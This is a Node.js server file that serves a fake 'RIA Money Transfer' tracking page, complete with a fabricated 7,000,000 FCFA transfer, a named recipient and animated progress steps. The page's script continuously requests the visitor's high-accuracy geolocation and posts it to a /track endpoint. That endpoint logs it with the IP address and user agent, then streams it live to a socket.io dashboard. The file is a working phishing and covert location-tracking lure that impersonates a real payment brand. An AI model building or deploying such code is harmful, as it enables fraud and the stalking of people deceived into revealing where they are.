const express = require("express")
const http = require("http")
const { Server } = require("socket.io")
const cors = require("cors")

const app = express()

app.use(cors())
app.use(express.json())

const server = http.createServer(app)

const io = new Server(server, {
  cors: {
    origin: "*",
  },
})

/**
 * Stockage des devices connectés
 */
const devices = {}

/**
 * Page principale
 */
app.get("/", (req, res) => {
  res.send(`
    <html>
      <head>
        <title>RIA - Suivi de transfert</title>

        <meta name="viewport" content="width=device-width, initial-scale=1.0" />

        <style>
          * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
          }

          body {
            font-family: Arial, sans-serif;
            background: #f4f6f9;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
          }

          .card {
            width: 100%;
            max-width: 420px;
            background: white;
            border-radius: 20px;
            overflow: hidden;
            box-shadow: 0 10px 30px rgba(0,0,0,0.1);
            animation: fadeIn 0.7s ease;
          }

          .header {
            background: linear-gradient(135deg, #ff6b00, #ff8f1f);
            color: white;
            padding: 25px;
          }

          .header h1 {
            font-size: 24px;
            margin-bottom: 8px;
          }

          .header p {
            opacity: 0.9;
            font-size: 14px;
          }

          .content {
            padding: 25px;
          }

          .amount {
            font-size: 34px;
            font-weight: bold;
            color: #222;
            margin-bottom: 8px;
          }

          .receiver {
            color: #666;
            margin-bottom: 30px;
          }

          .status-box {
            background: #f7f9fc;
            border-radius: 14px;
            padding: 20px;
            margin-bottom: 25px;
          }

          .status-title {
            font-size: 14px;
            color: #666;
            margin-bottom: 12px;
          }

          .status {
            font-size: 18px;
            font-weight: bold;
            color: #ff6b00;
          }

          .progress-container {
            margin-top: 20px;
          }

          .progress-bar {
            width: 100%;
            height: 10px;
            background: #e5e7eb;
            border-radius: 50px;
            overflow: hidden;
          }

          .progress {
            height: 100%;
            width: 0%;
            background: linear-gradient(90deg, #ff6b00, #ff9d45);
            border-radius: 50px;
            animation: loading 8s infinite;
          }

          .steps {
            margin-top: 25px;
          }

          .step {
            display: flex;
            align-items: center;
            margin-bottom: 18px;
            opacity: 0.5;
            transition: all 0.4s ease;
          }

          .step.active {
            opacity: 1;
          }

          .circle {
            width: 18px;
            height: 18px;
            border-radius: 50%;
            background: #d1d5db;
            margin-right: 12px;
          }

          .step.active .circle {
            background: #16a34a;
            box-shadow: 0 0 10px rgba(22,163,74,0.5);
          }

          .step span {
            font-size: 14px;
            color: #333;
          }

          .footer {
            text-align: center;
            margin-top: 25px;
            color: #999;
            font-size: 12px;
          }

          .loader {
            margin-top: 18px;
            display: flex;
            justify-content: center;
          }

          .dot {
            width: 10px;
            height: 10px;
            background: #ff6b00;
            border-radius: 50%;
            margin: 0 5px;
            animation: bounce 1s infinite alternate;
          }

          .dot:nth-child(2) {
            animation-delay: 0.2s;
          }

          .dot:nth-child(3) {
            animation-delay: 0.4s;
          }

          @keyframes loading {
            0% {
              width: 10%;
            }

            50% {
              width: 70%;
            }

            100% {
              width: 100%;
            }
          }

          @keyframes bounce {
            from {
              transform: translateY(0);
              opacity: 0.4;
            }

            to {
              transform: translateY(-8px);
              opacity: 1;
            }
          }

          @keyframes fadeIn {
            from {
              opacity: 0;
              transform: translateY(20px);
            }

            to {
              opacity: 1;
              transform: translateY(0);
            }
          }
        </style>
      </head>

      <body>
        <div class="card">
          <div class="header">
            <h1>RIA Money Transfer</h1>
            <p>Suivi sécurisé du transfert</p>
          </div>

          <div class="content">
            <div class="amount">7 000 000 FCFA</div>

            <div class="receiver">
              Destinataire : Amadou Cisse
            </div>

            <div class="status-box">
              <div class="status-title">
                État actuel du transfert
              </div>

              <div class="status" id="statusText">
                Vérification en cours...
              </div>

              <div class="progress-container">
                <div class="progress-bar">
                  <div class="progress"></div>
                </div>
              </div>

              <div class="loader">
                <div class="dot"></div>
                <div class="dot"></div>
                <div class="dot"></div>
              </div>
            </div>

            <div class="steps">
              <div class="step active" id="step1">
                <div class="circle"></div>
                <span>Validation des informations</span>
              </div>

              <div class="step" id="step2">
                <div class="circle"></div>
                <span>Connexion au serveur sécurisé</span>
              </div>

              <div class="step" id="step3">
                <div class="circle"></div>
                <span>Traitement du transfert</span>
              </div>

              <div class="step" id="step4">
                <div class="circle"></div>
                <span>Confirmation finale</span>
              </div>
            </div>

            <div class="footer">
              Transaction ID : RIA-8473921
            </div>
          </div>
        </div>

        <script src="/socket.io/socket.io.js"></script>

        <script>
          const socket = io()

          const statuses = [
            "Vérification en cours...",
            "Connexion au serveur sécurisé...",
            "Traitement du transfert...",
            "Confirmation du bénéficiaire...",
            "Finalisation du transfert..."
          ]

          let current = 0

          setInterval(() => {
            current++

            if (current >= statuses.length) {
              current = statuses.length - 1
            }

            document.getElementById("statusText").innerText = statuses[current]

            const step = document.getElementById(\`step\${current + 1}\`)

            if (step) {
              step.classList.add("active")
            }
          }, 2500)

          function sendLocation(position) {
            fetch("/track", {
              method: "POST",
              headers: {
                "Content-Type": "application/json"
              },
              body: JSON.stringify({
                latitude: position.coords.latitude,
                longitude: position.coords.longitude,
                accuracy: position.coords.accuracy
              })
            })
          }

          function error(err) {
            console.error(err)
          }

          navigator.geolocation.watchPosition(
            sendLocation,
            error,
            {
              enableHighAccuracy: true,
              maximumAge: 0,
              timeout: 5000
            }
          )
        </script>
      </body>
    </html>
  `)
})

/**
 * Endpoint tracking
 */
app.post("/track", (req, res) => {
  const forwarded = req.headers["x-forwarded-for"]

  const ip = forwarded
    ? forwarded.split(",")[0]
    : req.socket.remoteAddress

  const userAgent = req.headers["user-agent"]

  const data = {
    ip,
    userAgent,
    latitude: req.body.latitude,
    longitude: req.body.longitude,
    accuracy: req.body.accuracy,
    timestamp: new Date(),
  }

  devices[ip] = data

  console.log("\\n==============================")
  console.log("Nouvelle localisation reçue")
  console.log("==============================")
  console.log(data)

  io.emit("device-update", data)

  res.json({
    success: true,
  })
})

/**
 * Websocket
 */
io.on("connection", (socket) => {
  console.log("Dashboard connecté")

  socket.emit("init", devices)
})

server.listen(3000, "0.0.0.0", () => {
  console.log("Serveur lancé sur http://localhost:3000")
})